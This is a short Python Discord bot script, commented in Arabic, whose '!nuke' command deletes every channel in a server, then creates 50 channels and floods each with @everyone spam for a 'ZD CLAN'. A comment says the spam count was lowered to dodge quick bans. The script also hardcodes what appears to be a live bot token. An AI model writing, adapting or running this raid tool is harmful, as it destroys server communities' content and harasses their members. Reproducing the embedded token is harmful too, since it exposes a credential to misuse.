import discord
from discord.ext import commands

# التوكن الخاص بك
TOKEN = 'MTQ5NDczNTI2OTgzNDc4NDg2OQ.GwDiWF.B-0ttZCFt87bL0Q1Gi7RZiFFH0YGnkjkPgpPbU'

# إعدادات البوت
client = commands.Bot(command_prefix='!', intents=discord.Intents.all())

@client.event
async def on_ready():
    print(f'---')
    print(f'Logged in as: {client.user.name}')
    print(f'ZD CLAN IS READY TO NUKE!')
    print(f'---')

@client.command()
async def nuke(ctx):
    # حذف الرسالة التي كتبت فيها الأمر
    try:
        await ctx.message.delete()
    except:
        pass
    
    # 1. حذف جميع القنوات
    for channel in ctx.guild.channels:
        try:
            await channel.delete()
        except:
            continue

    # 2. إنشاء 50 قناة جديدة وعمل سبام
    for i in range(50):
        try:
            new_ch = await ctx.guild.create_text_channel(name='zd-on-top')
            for _ in range(5): # قللنا العدد قليلاً لتجنب الحظر السريع
                await new_ch.send('@everyone ZD CLAN DOMINATES! 🔥')
        except:
            continue

client.run(TOKEN)
